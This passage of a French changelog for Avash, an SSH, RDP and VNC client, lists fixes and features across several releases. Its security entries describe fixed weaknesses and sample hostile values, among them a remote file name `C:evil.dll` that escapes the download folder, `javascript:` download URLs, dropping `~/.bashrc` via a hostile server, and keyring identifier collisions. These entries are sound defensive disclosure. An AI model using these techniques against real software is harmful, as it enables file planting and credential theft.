# Journal des modifications

Toutes les modifications notables d'Avash sont consignées dans ce fichier.

Le format s'inspire de [Keep a Changelog](https://keepachangelog.com/fr/1.1.0/),
et le projet suit le [versionnage sémantique](https://semver.org/lang/fr/).

## [Non publié]

## [0.19.0] - 2026-12-05

### Sécurité

- Bureau distant : les fichiers reçus par le presse-papiers s'écrivent
  désormais par rapport au dossier du lot ouvert une fois pour toutes, et
  plus par leur chemin. Un lien glissé à la place du dossier ou d'un
  sous-dossier pendant la réception ne peut plus faire écrire ailleurs
  (#206).

### Modifié

- Connexion directe : l'utilisateur n'est plus obligatoire pour valider.
  S'il manque, Avash le demande à la connexion, dans la boîte du mot de
  passe, sans le préremplir : seul en SSH (le mot de passe ne vient ensuite
  que si le serveur le réclame), avec le mot de passe en RDP.
- Le champ d'adresse s'appelle partout « Adresse (IP ou nom d'hôte) ».
- La barre latérale ne répète plus le nom et la version : « Avash » n'est
  écrit qu'une fois, dans la barre de titre, et la version reste sur la
  pastille du haut, qui vérifie les mises à jour.
- Page d'accueil refaite : le logo, quatre actions expliquées (connexion
  directe, clés SSH, tunnels, import) et les raccourcis clavier en colonnes,
  à la place du slogan.
- Vocabulaire accordé dans toute l'interface (#203) : tutoiement partout
  (six messages vouvoyaient encore), « ce poste » pour l'ordinateur de
  l'utilisateur, « bureau distant » là où RDP et VNC sont concernés,
  « journal des sessions » sous un seul nom, « Importer des hôtes » (le mot
  « session » reste celui de PuTTY et de MobaXterm). En anglais :
  « session log » et « this computer » partout.

### Corrigé

- Bureau distant : après un mot de passe refusé, l'écran « connexion
  fermée » propose « Autres identifiants… » pour en saisir de nouveaux et,
  si l'on coche « mémoriser », remplacer celui du trousseau. « Reconnecter »
  renvoyait le même, et il fallait passer par « Oublier le mot de passe »
  dans le menu du bureau (#201).
- Menu d'un hôte SSH : l'entrée « Journaliser les commandes de cette
  connexion » y est de nouveau. Elle s'était retrouvée dans le menu des
  bureaux distants, où elle ne faisait rien.
- Connexion directe RDP : une première connexion sans mot de passe échouait
  au lieu de le demander, et il fallait recliquer sur le bureau dans la
  barre latérale. Le mot de passe est maintenant demandé, sauf s'il est déjà
  au trousseau.

## [0.18.7] - 2026-12-05

### Modifié

- **Version de maintenance** : retouches d'affichage sans effet sur les
  connexions ni sur les données enregistrées. Dans le README, le badge
  de sécurité ne déborde plus de son cadre.

## [0.18.6] - 2026-12-05

### Sécurité

- **Trousseau : deux bureaux distants distincts n'ont plus jamais le même
  identifiant** (#178). Les comptes RDP et VNC gardaient la forme
  `rdp:user@hôte:port`, qui se décodait de plusieurs façons dès qu'un `@` ou
  un `:` (adresse IPv6) entrait dans l'utilisateur ou l'hôte : l'utilisateur
  « a@b » sur « c » et l'utilisateur « a » sur « b@c » partageaient une
  entrée, donc un mot de passe mémorisé, qui pouvait partir vers le mauvais
  serveur. Même remède que pour SSH (#149) : `rdp:user@hôte:port/v2`, avec
  `%`, `@`, `:`, `[` et `]` encodés. Un mot de passe déjà mémorisé est
  retrouvé et déplacé sous le nouvel identifiant quand l'ancien n'a qu'une
  lecture possible ; sinon il n'est jamais relu et vous est redemandé une
  fois. C'est le cas d'un compte RDP en `utilisateur@domaine` : son ancienne
  entrée reste dans le trousseau, à retirer à la main.

### Corrigé

- **Terminal : les couleurs 24 bits s'affichent aussi sans accélération
  graphique** (#229). Sous Linux, où le terminal est dessiné par la page et
  non par la carte graphique, tout texte en couleur « vraie » (vim ou neovim
  avec `termguicolors`, bat, delta, les invites récentes) sortait dans la
  couleur par défaut : xterm.js pose ces couleurs par un attribut `style`,
  que la politique de sécurité de contenu refusait sans bruit. Les 16
  couleurs et la palette de 256 n'étaient pas touchées. L'attribut passe
  désormais par le CSSOM, sans assouplir la politique.

- **Un `cargo test` nu ne touche plus le trousseau du poste** (#180). Des
  tests du cœur écrivent exprès dans le vrai trousseau du système, et d'autres
  l'interrogent ; `check.sh` et le crochet pre-commit détournaient déjà le bus
  de session, mais lancés à la main ils ouvraient une demande de
  déverrouillage et l'attendaient sans limite. Dans un binaire de test,
  l'accès au vrai trousseau est maintenant refusé avant tout appel, sauf sous
  `AVASH_TESTS_TROUSSEAU_REEL=1`, que la chaîne d'intégration pose (Linux,
  Windows, macOS) ; sous cette dérogation, un trousseau qui ne répond pas en
  deux minutes arrête les tests en le disant. Les tests de l'interface sont
  couverts aussi : le diagnostic sondait le vrai trousseau, et le journal de
  session l'atteignait entre deux tests. Les exemples `keyring_check` et
  `keyring_persist`, qui parlent au vrai trousseau, demandent la même
  variable.
- **Configuration SSH : la casse d'un bloc `Host` compte, comme chez
  OpenSSH** (#177). Avash comparait les motifs `Host` et l'alias en
  minuscules ; OpenSSH les compare tels quels. Avec `Host prod` (User, Port)
  puis `Host PROD` (HostName), `ssh PROD` n'applique que le second bloc, alors
  qu'Avash appliquait les deux et se connectait avec l'utilisateur et le port
  de l'autre hôte. Même règle pour les motifs à joker et les négations
  (`Host *.Corp !Bad.Corp`), pour les rebonds et pour le repérage d'un
  mandataire. Un test compare désormais la résolution à `ssh -G` quand `ssh`
  est installé.

## [0.18.5] - 2026-12-04

### Corrigé

- **Journal : une commande complétée par Tab n'est plus prise pour une saisie
  sans écho.** Après une complétion (`cd /va` Tab devient `cd /var/`), ce qui
  était tapé ensuite s'affichait derrière un texte que le clavier n'avait pas
  envoyé : le détecteur de secrets ne retrouvait plus la frappe à la fin de
  la ligne et retirait la commande des documents comme « saisie sans écho ».
  Il suit maintenant ce que le shell écrit après Tab, Ctrl+E, Ctrl+F ou une
  flèche, pour un texte déjà vu en écho seulement : un mot de passe tapé
  ensuite sans écho reste marqué. Vérifié sur les octets réels de bash et de
  zsh. Limite gardée par prudence : si Tab part avant l'écho des dernières
  lettres et que tout revient dans un seul bloc, la commande reste marquée.
- **Journal : une commande tapée en avance n'est plus absente des
  documents** (#221). Taper `sleep 3; echo termine`, Entrée, puis `echo
  avance`, Entrée, pendant l'attente : sous bash, zsh et fish avec
  l'intégration du shell (OSC 133), la procédure et la doc client n'avaient
  aucune étape `echo avance`, et rien ne le disait.
  - Le relevé des commandes jetait toute frappe partie pendant qu'une
    commande tourne, parce qu'elle va d'ordinaire au programme (le mot de
    passe tapé à `sudo`). Il la garde désormais le temps de savoir : la ligne
    est notée si le shell la réaffiche à son invite et la lance, jamais
    autrement. Un mot de passe tapé sans écho n'est pas réaffiché, donc
    jamais noté, et il est oublié dès que le shell a repris la main. La ligne
    commencée en avance et finie à l'invite est notée entière ; Ctrl+C jette
    ce qui attendait.
  - La sortie de chaque étape suit le lancement que le shell annonce, à
    l'octet près : la fin de sortie de la commande en cours (`termine`) ne
    disparaît plus, deux commandes d'avance lancées d'un bloc gardent chacune
    la leur, et l'écho brut de la ligne tapée en avance n'est plus compté
    dans la sortie de la commande précédente.
  - **Une commande lancée que le relevé n'a pas** (ligne éditée aux flèches
    en avance, par exemple) est désormais dite en tête de chaque document :
    « Commandes lancées sans relevé (absentes de ce document) : N ».
  - Reste, par choix : quand la sortie de la commande en cours coupe l'écho
    de la ligne en pleine frappe, le repérage des mots de passe la tient
    toujours pour une saisie sans écho. L'étape existe, comptée parmi les
    « Étapes omises […] parce qu'elles touchent un secret » et visible dans
    l'audit ; le repérage n'a pas été assoupli. Sans intégration du shell,
    la commande était déjà notée ; la sortie de la commande en cours y passe
    à l'étape suivante, faute de marqueur pour les séparer.

## [0.18.4] - 2026-12-04

### Sécurité

- **La sécurité RDP standard est un mode dégradé, et gardé comme tel** (#212).
  Elle n'authentifie pas le serveur et chiffre en RC4 : quelqu'un placé sur
  le réseau peut lire le mot de passe et toute la session. Ce qu'Avash fait
  pour qu'elle ne serve que là où elle est inévitable :
  - **refus par défaut, et une boîte native** : la page peut demander la
    question, pas y répondre, et aucun script de la webview ne peut passer
    l'accord ni l'inscrire dans une fiche. Seul un clic explicite consent ;
    Entrée, Échap et la fermeture de la fenêtre renoncent. Cet accord est
    distinct de « sans NLA » et de « TLS hérité » ;
  - **jamais d'abaissement** : l'offre initiale reste NLA (ou TLS). Avant de
    poser la question, puis avant chaque connexion sous un accord mémorisé,
    le processus RDP vérifie que le serveur retient cette sécurité même
    quand TLS lui est offert. Un serveur qui sait faire TLS ou NLA est
    rejoint ainsi, accord ou non ;
  - **un hôte connu en TLS n'est jamais rejoint en RC4** : s'il se dit
    soudain « standard seule », la connexion est refusée sans que la
    question soit posée, et le message demande de vérifier le serveur avant
    de toucher au fichier de confiance ;
  - **clé du serveur épinglée**, sous un préfixe `rsa:` qui la distingue
    d'un certificat TLS dans `rdp_known_hosts` ; une clé différente est
    refusée. L'accord porte sur la clé que la boîte a lue, et sans elle
    aucun premier contact n'a lieu ; un accord
    mémorisé ne vaut que sous une épingle qui concorde, sinon la question
    est reposée ; « toujours pour cet hôte » ne s'inscrit qu'une fois la
    session ouverte ;
  - **une clé RSA de moins de 1024 bits se dit** : la boîte prévient que le
    trafic enregistré pourra être déchiffré plus tard, et que l'épinglage
    n'y change rien ;
  - **RC4 à 128 bits seulement** : les variantes à 40 et 56 bits, l'absence
    de chiffrement, le niveau où le serveur ne chiffre pas ce qu'il envoie
    et la variante FIPS (3DES, non éprouvée) sont refusés, avant toute
    question, avec le réglage à changer ;
  - en session, **toute donnée en clair ou mal signée ferme la connexion**
    (seul l'échange de licence du début est admis en clair), et une
    redirection de serveur est refusée ; les clés de session sont effacées
    de la mémoire à la fermeture ;
  - la marque **RC4** sur l'onglet vient du processus RDP, d'après le
    transport réellement monté, pas de l'option demandée.

  Un serveur épinglé ainsi qui propose un jour TLS est refusé avec un message
  qui le dit et explique comment retirer l'ancienne épingle. L'accord se voit
  et se retire dans la fiche du bureau, pour toutes les fiches du même
  serveur et du même compte. Voir `SECURITY.md`,
  « Sécurité RDP standard ».

### Ajouté

- **Connexion aux serveurs qui ne parlent que l'ancienne sécurité RDP**
  (#212). Signalé depuis Windows 11 contre un xrdp de travail, impossible à
  reconfigurer : « Ce serveur n'accepte que l'ancienne sécurité RDP », sans
  issue. C'est le cas classique d'un xrdp Debian ou Ubuntu en
  `security_layer=negotiate` dont le service ne peut pas lire sa clé privée
  (`Cannot read private key file /etc/xrdp/key.pem: Permission denied` dans
  son journal) : TLS n'y démarre jamais, quoi qu'on lui offre. Avash parle
  désormais cette sécurité (MS-RDPBCGR §5.3 : échange de clé RSA, RC4 à
  128 bits), comme un mode dégradé et sur votre accord seulement. Une boîte
  native dit ce que cela coûte ; **« Se connecter quand même »** y demande un
  clic, et pour un bureau enregistré une seconde boîte propose **« Toujours
  pour cet hôte »**, qui se retire ensuite dans sa fiche. L'onglet d'une telle session porte la marque
  **RC4** tant qu'elle vit. Le message rappelle le vrai remède, côté
  serveur : `adduser xrdp ssl-cert` puis redémarrer xrdp, ou sortir de
  `security_layer=rdp`.
- **Conformité : trois xrdp réels en sécurité RDP standard** dans le parc
  (`scripts/parc-rdp.sh up standard`), dont le cas signalé reproduit tel quel
  (Debian 12, xrdp 0.9.21.1, clé privée illisible). `conformite.sh standard`
  vérifie le refus par défaut, la connexion sur consentement, l'épinglage de
  la clé du serveur, le refus sans question d'un hôte connu en TLS, l'accord
  mémorisé lié à l'épingle, le refus de RC4 à 40 bits, et que la session survit au
  renouvellement des clés dans les deux sens ; `conformite.sh xfce` vérifie
  qu'un serveur capable de TLS n'est jamais abaissé.
- **Cible de fuzzing `securite_standard`** : le certificat du serveur (deux
  formes), sa réponse MCS et les PDU chiffrés d'une session, que rien
  n'authentifie dans ce mode.

### Corrigé

- **Un bureau xrdp ne se ferme plus quand sa taille change à la mire de
  connexion** (#213, suite). Depuis la 0.18.3, une demande de nouvelle taille
  reçue par xrdp pendant qu'il montre encore sa mire fermait la session sur
  « réactivation : unexpected server message ». À cet écran, xrdp repeint la
  mire sans attendre la fin de la renégociation ; la bibliothèque tenait ces
  images pour une faute de protocole. Elles sont maintenant mises de côté
  puis appliquées à l'image redimensionnée. Vérifié contre xrdp 0.9.21.1
  (Debian 12) ; le contrôle de conformité redimensionne désormais aussi à la
  mire.
- **Un onglet SSH actif ne fait plus demander une autre taille au bureau
  distant** (#213, suite). La barre de sécurité d'un onglet SSH (28 px) et son
  panneau SFTP rognaient la zone mesurée : un bureau ouvert depuis un onglet
  SSH négociait une taille trop petite puis en demandait une autre 130 ms
  après la connexion, et chaque retour d'un onglet SSH vers un bureau lançait
  deux renégociations. Personne n'avait touché à la fenêtre. Contre un xrdp,
  c'est ce qui figeait l'écran en 0.18.2 sans redimensionnement, et ce qui
  fermait la session en 0.18.3 (point précédent). La zone est maintenant
  mesurée telle que le bureau l'occupera, et le rattrapage de taille au
  changement d'onglet attend que la page soit posée.

- **Les portes locales ne touchent plus le trousseau du poste.** `check.sh` et
  le crochet pre-commit détournent le bus de session avant leurs tests Rust :
  un commit lancé depuis une session graphique ouvrait une demande de
  déverrouillage du trousseau et attendait la réponse (1 h 08 le 3 décembre
  2026). `AVASH_TESTS_TROUSSEAU_REEL=1` rejoue ces tests contre le vrai
  trousseau.

## [0.18.3] - 2026-12-03

### Sécurité

- **Recevoir les fichiers d'un bureau distant se confirme dans une boîte
  native, et ils arrivent dans un dossier neuf** (#168, relecture adverse du
  2 décembre 2026). Le message `RECEVOIR` du WebSocket portait le dossier
  d'arrivée et valait consentement : un script de la webview pouvait
  accepter seul et, allié à un serveur hostile qui choisit les noms, faire
  déposer `~/.bashrc`. Et sous Linux, un `XDG_DOWNLOAD_DIR="$HOME/"` faisait
  recevoir directement dans le répertoire personnel (`.config/autostart`
  à portée). Désormais l'application montre la liste (premiers noms, noms
  cachés signalés, nombre, taille, destination) dans une boîte native ; sur
  « Recevoir » seulement, elle crée
  `Téléchargements/Avash/<hôte>-<AAAAMMJJ-HHMMSS>` en 0700 (jamais le
  répertoire personnel lui-même) et donne au processus RDP un accord à usage
  unique, lié au numéro du lot et à l'empreinte SHA-256 de sa liste. Les
  fichiers reçus naissent en 0600, les sous-dossiers en 0700. Sous Unix,
  `Avash` doit être au compte courant et fermé aux autres comptes, et le
  dossier des téléchargements comme chacun de ses ancêtres (liens résolus,
  vérifiés avant toute création) au compte courant ou à root, protégés par
  le bit collant s'ils sont ouverts à d'autres ; sinon la réception est
  refusée. La boîte nomme le bureau d'où viennent les fichiers, ne s'ouvre
  qu'une fois à la fois par onglet, laisse trois secondes de répit après
  « Annuler », et ni Entrée ni la fermeture de la boîte n'y acceptent : elle
  a trois boutons, « Ne pas recevoir » en premier, « Recevoir » au milieu,
  et « Annuler », qui est aussi la réponse de la croix et d'Échap (#215 ;
  avec deux boutons, fermer la boîte valait « Recevoir » sous Linux et
  Windows, relevé le 3 décembre 2026 avant toute publication). Un `%` dans
  un nom de fichier distant ne peut plus servir de format à la boîte GTK.
  Un lot que le distant remplace ou qu'un rechargement de la page
  abandonne n'est plus proposé, et un hôte au nom de périphérique Windows
  (`con.…`) donne un dossier préfixé `rdp-`.
- **« Ouvrir le dossier » après une réception n'ouvre que les dossiers de
  réception créés par Avash**, plus n'importe quel dossier nommé par la
  page.

- **Le site ne pose en lien de téléchargement qu'une URL de version du
  dépôt, en https.** La liste des fichiers de la dernière version reprenait
  telle quelle l'URL rendue par l'API GitHub ; une URL en clair, hors de
  GitHub ou en `javascript:` y serait devenue un lien. L'URL est analysée et
  normalisée (`..`, `%2e%2e` compris) avant d'être jugée ; refusée, elle est
  écartée et la page garde son lien statique vers la page des versions ;
  un test joue `site/site.js` dans `./check.sh` (#190).
- **Les traductions échappent leurs valeurs pour le HTML.** `t()` insérait
  ses variables telles quelles ; aucun appel n'était exploitable, mais un nom
  de fichier distant n'avait qu'un `innerHTML` à rejoindre. Les valeurs sont
  désormais échappées par défaut (et un `$&` ou `$'` dans une valeur reste du
  texte), la variante brute `tTexte()` sert au texte simple et au terminal,
  et une garde de `./check.sh` n'admet `t()` à variables que dans
  l'expression même d'un puits HTML (#192).

### Ajouté

- **« Vérifier les mises à jour » dans les Paramètres**, section « À propos »,
  avec la version installée ; le résultat (« à jour ») s'y lit aussi. Le
  numéro de version de la barre latérale, qui fait la même chose, se souligne
  au survol et au focus clavier : rien ne disait qu'il était cliquable ; son
  nom accessible dit « v0.18.2, vérifier les mises à jour ». Le bouton des
  Paramètres se désactive le temps d'une vérification, et deux vérifications
  rapprochées ne laissent plus la pastille sur « à jour » (#186).
- **Les connexions directes se rouvrent aussi au lancement.** L'accueil, qui
  proposait de rouvrir les hôtes déclarés et les bureaux enregistrés, propose
  désormais les connexions directes SSH, RDP et VNC ouvertes à la fermeture.
  Seuls l'hôte, le port et l'utilisateur sont retenus, au plus huit, jamais un
  mot de passe, une clé ni une phrase de passe ; « Rouvrir » demande le mot de
  passe de chacune, cible entière affichée, et une boîte annulée passe à la
  suivante. Une connexion n'est retenue qu'une fois établie ; une adresse
  porteuse de « @ » ou d'un espace, un utilisateur porteur de « : » sont
  refusés dès le formulaire (« alice:motdepasse@srv » glissait le mot de
  passe dans la mémoire) (#189).

### Corrigé

- **Le bureau d'un xrdp ne reste plus figé après un changement de taille de
  la fenêtre** (#213). Sur un xrdp 0.9.21 (Debian 12, bureau GNOME), l'écran
  ne se rafraîchissait plus, « sauf pour certains menus », dès que la fenêtre
  d'Avash était agrandie, réduite ou déplacée sur un écran d'une autre
  échelle. xrdp tient un client dont le numéro de build annoncé ne dépasse
  pas 419 pour incapable de changer de définition : il redimensionnait quand
  même la session et son serveur X, sans le dire. Avash annonçait 0 et
  gardait donc l'ancienne image, à l'ancienne taille, où n'arrivaient plus
  que les zones repeintes, dessinées aux coordonnées du nouveau bureau. mstsc
  annonce le build de Windows, d'où son bon fonctionnement contre le même
  serveur. Avash annonce désormais 2600, et accepte le Deactivate All de
  six octets par lequel xrdp ouvre alors la renégociation (il lui manque le
  `shareId`, ce qui fermait la session). Le parc de conformité ouvre enfin un
  vrai bureau, XFCE et GNOME, y redimensionne et exige que l'image suive : il
  ne regardait jusque-là que la mire de connexion de xrdp, et la session de
  son conteneur GNOME mourait à l'ouverture sans que rien le signale.
- **La forme `Clé=Valeur` de `~/.ssh/config` est lue** (#145). OpenSSH
  accepte `HostName=exemple.com`, `User = adrien` ou `Host=prod` (un seul
  `=`, blancs facultatifs autour) ; Avash ne découpait que sur le blanc et
  laissait l'hôte sans adresse ni utilisateur, alors que `ssh prod` s'y
  connectait. Pire, un bloc `Host=b` n'était pas reconnu comme un bloc :
  supprimer l'hôte qui le précédait l'emportait avec lui. Lecture, `Include`,
  édition, suppression et rangement découpent désormais comme OpenSSH, y
  compris un mot-clé vide au premier découpage (`=Host b`) ou guillemeté
  (`"User" u1`).
- **Un commentaire de fin de ligne n'entre plus dans la valeur** (#147).
  `HostName srv # note` donnait l'adresse « srv # note », et `Host prod #
  ancien` listait les hôtes fantômes `#` et `ancien`. OpenSSH (vérifié sur
  10.6p2 par `ssh -G`) coupe la ligne au `#` qui ouvre un mot hors
  guillemets : Avash fait de même, `srv#note` et `"a # b"` restent entiers.
  Modifier un hôte garde ces commentaires sur les lignes réécrites, et
  l'enregistrement refuse un nom, une adresse, un utilisateur, une clé ou un
  rebond dont un mot commence par `#` (`User #root` faisait rejeter tout le
  fichier par `ssh`).
- **Retirer ou modifier un hôte ne touche plus aux lignes vides du reste du
  fichier** (#148). Chaque suite de trois lignes vides ou plus de
  `~/.ssh/config` était réduite à deux, même loin du bloc concerné, et
  `git diff` d'un dépôt de dotfiles montrait ce bruit à côté du vrai
  changement. Seul le séparateur rendu orphelin par le bloc retiré part
  désormais (celui qui précédait le dernier bloc compris) ; le reste du
  fichier est réécrit à l'octet près, en LF comme en CRLF, et un fichier sans
  saut de ligne final n'en gagne plus.
- **Sécurité : deux comptes SSH ne partagent plus une entrée du trousseau**
  (#149). L'identifiant `user@hôte:port` était ambigu : l'utilisateur « a@b »
  sur l'hôte « c » et l'utilisateur « a » sur l'hôte « b@c » partageaient le
  même mot de passe mémorisé. Les identifiants deviennent `user@hôte:port/v2`,
  `%`, `@`, `:`, `[` et `]` encodés en `%XX` (adresse IPv6 littérale
  comprise). Un mot de passe mémorisé par une version précédente est relu et
  déplacé automatiquement, sauf si son ancien identifiant était ambigu : il
  est alors redemandé, plutôt que de risquer le secret d'un autre compte.
  « Oublier le mot de passe » retire l'ancienne entrée avant la nouvelle :
  un échec ne laisse plus l'ancienne renaître au chargement suivant. Les
  comptes RDP et VNC gardent pour l'instant leur forme ambiguë
  (`rdp:user@hôte:port`).
- **Sécurité : la `.pub` d'une clé générée ne suit plus un lien symbolique**
  (#150). Elle était écrite par un simple `write`, qui suit un lien posé sous
  son nom et écrase sans garde ; elle naît désormais comme la clé privée,
  dans un fichier neuf (`create_new`, qui refuse un lien posé sous ce nom,
  0644), et un lien pendant compte comme un nom déjà pris. Si son écriture
  échoue, la clé privée est retirée : elle restait sur le disque, absente de
  la liste des clés mais occupant le nom (« une clé nommée X existe déjà »).
  Une écriture interrompue (disque plein) ne laisse plus non plus de clé
  tronquée.
- **Un caractère accentué coupé entre deux blocs reste entier** (#151). La
  sortie d'une commande (sonde d'OS, dépôt de clé, copie directe) était
  décodée bloc par bloc : un « é » à cheval sur deux messages du serveur
  devenait deux « � ». Les octets sont décodés une seule fois, à la fin.
- **Sécurité : une sortie plafonnée ne passe plus pour un succès** (#152).
  Au plafond de 1 Mio, la commande rendait sa sortie tronquée avec un code
  de sortie 0 que le serveur n'avait jamais envoyé : un dépôt de clé ou une
  copie directe bavards étaient annoncés réussis. Désormais le premier Mio
  est gardé et dit tronqué, et la suite est lue sans être gardée (64 Mio
  ou 2 s au plus, le canal est fermé ensuite) pour obtenir le vrai code de
  sortie. `avash run` affiche le premier Mio, finit par une ligne « sortie
  tronquée » sur la sortie d'erreur et sort avec ce vrai code ; s'il n'est
  pas arrivé, il le dit (« code de sortie inconnu ») et sort en 255, jamais
  en 0.
- **Une redirection distante sur le port 0 ne refuse plus sa première
  connexion** (#153). Une connexion arrivée avant que la réponse du serveur
  (le port choisi) soit enregistrée était refusée ; elle attend désormais
  cet enregistrement, au plus deux secondes, et seule une destination
  enregistrée est relayée, comme avant.
- **La liste en mémoire des clés d'hôte à montrer est bornée** (#157), comme
  son fichier : 512 entrées au plus.
- **Sécurité : un fichier au nom impossible sous Windows n'est plus écrit
  dans un flux caché** (#158). Télécharger seul un fichier distant nommé
  `cur:x` (Maildir) l'écrivait dans un flux de données alternatif NTFS,
  invisible, et `CON` dans le périphérique console, sans un mot. Le
  téléchargement est refusé avec un message, comme le dossier écarte déjà
  ces noms. Surtout, un nom distant à préfixe de lecteur (`C:evil.dll`)
  remplaçait tout le chemin et le fichier sortait du dossier de
  téléchargement : le nom distant est désormais vérifié avant d'être joint,
  pour un fichier comme pour un dossier. COM0, LPT0 et COM¹ à LPT³ sont
  reconnus comme noms réservés.
- **La progression d'un transfert ne dépasse plus 100 %** (#159) quand un
  fichier grossit pendant l'envoi (journal vivant). Le fichier part en entier
  et le total suit ce qui passe ; un gros fichier qui avait grossi n'est plus
  refusé pour « envoi incomplet ».
- **Une reprise d'envoi impossible dit pourquoi** (#160). Quand le fichier
  distant a raccourci depuis l'envoi interrompu, l'erreur le dit, tailles à
  l'appui, au lieu du seul refus d'écrasement.
- **Une `.ppk` protégée par phrase de passe échoue aussitôt** (#161). Avash
  lancé depuis un terminal restait bloqué sur la question de `puttygen`
  (« Enter passphrase to load key ») jusqu'à un Ctrl-C ; l'import échoue
  désormais tout de suite, avec la marche à suivre.
- **Une session PuTTY copiée d'un poste Windows n'est plus perdue en silence**
  (#162). Un fichier de session hors UTF-8 était sauté sans même compter
  dans le bilan ; il est décodé comme `MobaXterm.ini`, et compté comme
  ignoré si un champ repris (clé `.ppk` comprise) reste illisible, de même
  qu'un fichier au nom illisible.
- **ProxyJump : `bastion:2200` et `admin@bastion` se résolvent comme avec
  `ssh -J`** (#164). Seul un maillon nu était cherché dans `~/.ssh/config` :
  avec un port ou un utilisateur, Avash visait l'hôte littéral `bastion`,
  sans son adresse ni sa clé. Le port et l'utilisateur du maillon priment
  sur ceux du bloc, comme pour OpenSSH, et un maillon non déclaré prend les
  blocs à motif qui le visent (`Host *.corp`). Un rebond dont le bloc porte
  lui-même un `ProxyJump` ou une `ProxyCommand` est refusé, avec un
  message : Avash ne sait pas encore passer par ce mandataire et ne joint
  plus ce rebond en direct, par une autre route.
- **Tunnels : une ancienne erreur ne reste plus affichée indéfiniment**
  (#156). Une connexion réussie l'efface, une fois restée visible une
  minute ; un tunnel qui échoue à s'ouvrir ne reste plus noté « en cours »,
  sans effacer un « relancer » encore en vol (#165), et la doc de `TunnelDef::bind_port` ne promet plus un port 0 que la
  validation refuse, comme OpenSSH le refuse en `-L` et `-D` (#155).
- **Journal de session : un snippet non remis est signalé** (#166), comme
  une frappe non remise (« snippet not delivered »).

- **Le diagnostic d'un onglet RDP ne mêle plus deux sessions** (#163). Une
  session ouverte sous le même onglet qu'une autre reprenait son tampon de
  diagnostic, où l'ancien processus écrivait encore : une `Error:` de
  l'ancienne session pouvait passer pour la raison de la nouvelle.
- **Énumérer un très grand dossier partagé ne charge plus tout le dossier
  en mémoire** (#167). Le lecteur RDPDR lisait, triait et gardait chaque
  entrée avec ses métadonnées dès la première requête ; il lit désormais le
  dossier au fil des requêtes, une entrée à la fois, sans tri (MS-RDPEFS
  n'en promet aucun, l'Explorateur retrie).
- **L'offre de fichiers au bureau distant tient ses bornes** (#169) : le
  total des tailles sature au lieu de déborder, les fichiers et dossiers
  désignés comptent dans la limite de 10 000 éléments comme leur contenu, et
  la limite ne dépend plus de l'ordre du dossier (les liens ignorés ne
  comptent plus). Une date de fichier hors de ce que FILETIME représente est
  omise au lieu de déborder.

- **Une seule unité pour une taille : Kio, Mio, Gio (KiB, MiB, GiB en
  anglais).** Le SFTP, les tunnels, les enregistrements, les fichiers et le
  débit des bureaux distants divisaient par 1024 mais écrivaient « Ko »,
  pendant que les Paramètres du journal des sessions disaient déjà « Kio »
  pour le même octet. Une seule fonction écrit désormais toutes les tailles,
  avec une décimale et la virgule en français ; le trafic des tunnels suit la
  langue de l'interface, mots compris (« 2 connections », « 5 in total » en
  anglais), et le site affiche lui aussi « Mio »/« MiB » (#183).
- **Le presse-papiers d'un bureau VNC n'arrive plus en mojibake.** RFB le veut
  en Latin-1, mais la plupart des serveurs y mettent de l'UTF-8 : « é »
  arrivait « Ã© ». Un texte reçu qui forme de l'UTF-8 (au moins un caractère
  hors ASCII, ou une séquence coupée en fin de texte) se lit désormais en
  UTF-8, le reste en windows-1252 (« ’ », « € » d'UltraVNC et TightVNC) ;
  le texte collé part en UTF-8 vers un serveur qui a montré qu'il le parle,
  ou quand windows-1252 ne sait pas l'écrire. Un collage de plus de 16 Mio
  est écarté avec un avis, au lieu de couper la session sans un mot. Limites
  écrites dans `SECURITY.md` ; nouvelle cible de fuzz `vnc_texte_coupe`
  (#191).
- **Les dates courtes ont une année à quatre chiffres** : « 12/03/2026 » en
  français dans le SFTP et les enregistrements, au lieu de « 12/03/26 », seule
  année abrégée de l'interface. L'anglais garde la forme ISO « 2026-03-12 »
  (#184).
- **Le port par défaut se tait dans les onglets, jamais dans la boîte de mot
  de passe.** L'onglet d'une connexion directe s'écrit « adrien@srv » pour le
  22 (3389 en RDP, 5900 en VNC) et « adrien@srv:2222 » sinon ; il n'avait
  jusqu'ici aucun port, si bien que deux connexions à la même machine ne se
  distinguaient pas. La boîte de mot de passe, où l'on vérifie à qui part le
  secret, dit toujours le port, défaut compris, adresse IPv6 entre crochets ;
  celle d'un tunnel en composait une copie non nettoyée des caractères de
  contrôle et d'inversion de sens, elle passe par la même fonction ; même
  un tunnel dont l'hôte a quitté la configuration, et la ligne « Connexion à »
  d'une connexion directe, disent leur port. Une connexion directe sur un
  port non standard est désormais nommée « utilisateur@hôte:port » : un
  réglage du journal des commandes posé pour elle sous « utilisateur@hôte »
  est à refaire (il n'est pas reporté, faute de savoir à quel port il
  s'appliquait) (#185).

## [0.18.2] - 2026-12-02

### Corrigé

- **Un xrdp qui ne sait pas faire NLA propose de nouveau la connexion sans
  NLA.** Depuis Windows 11 vers un xrdp réglé en `security_layer=negotiate`,
  la connexion échouait sur « client advertised HYBRID | HYBRID_EX, but server
  selected STANDARD_RDP_SECURITY » : xrdp répondait par un protocole
  qu'Avash n'avait pas proposé, et cette réponse n'était pas reconnue. Avash
  pose maintenant la question habituelle, « Se connecter sans NLA », retenue
  pour ce serveur. Si le serveur n'accepte que l'ancienne sécurité RDP (sans
  TLS), le message dit quoi régler dans `/etc/xrdp/xrdp.ini` au lieu d'un code
  brut : Avash ne la propose toujours pas (chiffrement faible, serveur non
  authentifié).

### Sécurité

- **cross-spawn 7.1.2** (GHSA-ghv9-86vm-4v8m, injection de commande sous
  Windows en lançant un fichier batch) dans l'outillage de développement du
  front et de la suite bout en bout (ESLint) ; rien de livré n'en dépend.
  L'avis braces (GHSA-vfj7-8cjw-p6xm), accepté le 6 octobre faute de
  correctif, ne sort plus de l'audit et quitte la liste des avis acceptés.

## [0.18.1] - 2026-11-30

### Ajouté

- **Couleurs dans la procédure.** Case « Couleurs » de « Générer une doc »,
  cochée par défaut pour la procédure, décochée pour la doc client : les
  sorties colorées (`ls --color`, `grep --color`, `printf` avec SGR 30 à
  37, 90 à 97, `38;5;n`, `38;2;r;g;b`, gras) sortent en bloc HTML `<pre>` à
  `<span style="color:…">`, le reste des séquences toujours retiré, le
  texte échappé, jamais un caractère de contrôle. Le masquage passe d'abord
  sur le texte brut, les couleurs sont reposées autour, sans couper un
  masque. GitHub retire ces styles à l'affichage (le texte reste lisible) ;
  VS Code, Obsidian et Typora les montrent. Couleurs coupées : les blocs de
  code d'avant.
- **Les applications plein écran sont résumées.** vim, less, top (écran
  alterné, ou dessin à curseur caché) : la commande est dans le document,
  suivie de « Application plein écran : affichage non reproduit. » au lieu
